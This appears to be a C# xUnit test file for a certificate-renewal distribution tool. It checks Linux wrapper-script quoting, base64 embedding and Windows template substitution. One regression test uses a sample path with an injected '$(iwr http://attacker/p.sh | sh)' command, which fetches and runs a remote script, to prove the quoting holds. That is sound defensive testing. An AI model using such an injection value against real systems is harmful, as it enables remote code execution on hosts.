using Xunit;

namespace AutoCert.Distribution.Tests;

public sealed class RunCommandScriptsTests
{
    [Fact]
    public void BuildLinuxScriptPath_SameCertificateDifferentServices_ProducesDistinctPaths()
    {
        // A single Linux target can now reload multiple services (LinuxServices.ResolveServices) —
        // this collision-avoidance guarantee used to be indirectly provided via TargetType, now the
        // distributor loop passes distinct service ids directly, so pin it as its own invariant.
        var nginxPath = RunCommandScripts.BuildLinuxScriptPath("/opt/autocert", "example-com", "nginx");
        var apache2Path = RunCommandScripts.BuildLinuxScriptPath("/opt/autocert", "example-com", "apache2");

        Assert.NotEqual(nginxPath, apache2Path);
        Assert.Equal("/opt/autocert/renew-example-com-nginx.sh", nginxPath);
        Assert.Equal("/opt/autocert/renew-example-com-apache2.sh", apache2Path);
    }

    [Fact]
    public void BuildLinuxWrapperScript_SingleQuotesScriptDirectoryAndScriptPath()
    {
        var wrapper = RunCommandScripts.BuildLinuxWrapperScript("/opt/autocert", "/opt/autocert/renew-example-com-nginx.sh", "echo hi");

        Assert.Contains("mkdir -p '/opt/autocert'", wrapper, StringComparison.Ordinal);
        Assert.Contains("> '/opt/autocert/renew-example-com-nginx.sh'", wrapper, StringComparison.Ordinal);
        Assert.Contains("chmod +x '/opt/autocert/renew-example-com-nginx.sh'", wrapper, StringComparison.Ordinal);
        Assert.EndsWith("'/opt/autocert/renew-example-com-nginx.sh'", wrapper, StringComparison.Ordinal);
    }

    [Fact]
    public void BuildLinuxWrapperScript_ExitCodeOfLastCommandIsTheRenderedScriptsOwnExitCode()
    {
        // The wrapper's own exit code must be the real script's exit code — that only holds if
        // running the (quoted) script path is genuinely the wrapper's last command.
        var wrapper = RunCommandScripts.BuildLinuxWrapperScript("/opt/autocert", "/opt/autocert/renew-example-com-nginx.sh", "echo hi");
        var lines = wrapper.Split('\n');

        Assert.Equal("'/opt/autocert/renew-example-com-nginx.sh'", lines[^1]);
    }

    [Fact]
    public void BuildLinuxWrapperScript_WithMaliciousScriptPath_ContainsItOnlyInsideSingleQuotes()
    {
        // SEC-03 regression: certificateName (the only attacker-reachable component of scriptPath,
        // via BuildLinuxScriptPath) is validated at the registry boundary before this is ever
        // called with attacker-influenced input — but this method single-quotes regardless, as a
        // second, independent layer. Prove that even a value containing shell metacharacters can't
        // break out of the quoted context here.
        const string maliciousPath = "/opt/autocert/renew-$(iwr http://attacker/p.sh | sh)-nginx.sh";

        var wrapper = RunCommandScripts.BuildLinuxWrapperScript("/opt/autocert", maliciousPath, "echo hi");

        foreach (var line in wrapper.Split('\n'))
        {
            if (!line.Contains(maliciousPath, StringComparison.Ordinal))
            {
                continue;
            }

            Assert.Contains($"'{maliciousPath}'", line, StringComparison.Ordinal);
        }
    }

    [Fact]
    public void BuildLinuxWrapperScript_EmbedsRenderedScriptAsBase64()
    {
        var wrapper = RunCommandScripts.BuildLinuxWrapperScript("/opt/autocert", "/opt/autocert/renew-example-com-nginx.sh", "echo hi");

        var expectedBase64 = Convert.ToBase64String(System.Text.Encoding.UTF8.GetBytes("echo hi"));
        Assert.Contains($"echo '{expectedBase64}' | base64 -d", wrapper, StringComparison.Ordinal);
    }

    [Fact]
    public void RenderWindowsRdGatewayScript_SubstitutesThumbprint()
    {
        var rendered = RunCommandScripts.RenderWindowsRdGatewayScript("$Thumb = \"EXPECTED-THUMBPRINT\"", "0123456789ABCDEF0123456789ABCDEF01234567");

        Assert.Equal("$Thumb = \"0123456789ABCDEF0123456789ABCDEF01234567\"", rendered);
    }

    [Fact]
    public void RdGatewayTemplate_IsEmbeddedAndHasThumbprintPlaceholder()
    {
        var template = RunCommandScripts.LoadTemplate(typeof(RunCommandScripts).Assembly, "AutoCert.Distribution.Templates.rdgateway-windows-update.ps1");

        Assert.Contains("EXPECTED-THUMBPRINT", template, StringComparison.Ordinal);
    }

    [Fact]
    public void RenderWindowsRdsScript_SubstitutesVaultCertificateAndThumbprint()
    {
        var rendered = RunCommandScripts.RenderWindowsRdsScript(
            "$v = \"KEYVAULT-NAME\"; $c = \"CERTIFICATE-NAME\"; $t = \"EXPECTED-THUMBPRINT\"",
            "contoso-kv",
            "rds-example-com",
            "0123456789ABCDEF0123456789ABCDEF01234567");

        Assert.Equal("$v = \"contoso-kv\"; $c = \"rds-example-com\"; $t = \"0123456789ABCDEF0123456789ABCDEF01234567\"", rendered);
    }

    [Fact]
    public void RdsTemplate_IsEmbeddedWithAllThreePlaceholders()
    {
        var template = RunCommandScripts.LoadTemplate(typeof(RunCommandScripts).Assembly, "AutoCert.Distribution.Templates.rds-windows-update.ps1");

        Assert.Contains("KEYVAULT-NAME", template, StringComparison.Ordinal);
        Assert.Contains("CERTIFICATE-NAME", template, StringComparison.Ordinal);
        Assert.Contains("EXPECTED-THUMBPRINT", template, StringComparison.Ordinal);
    }
}
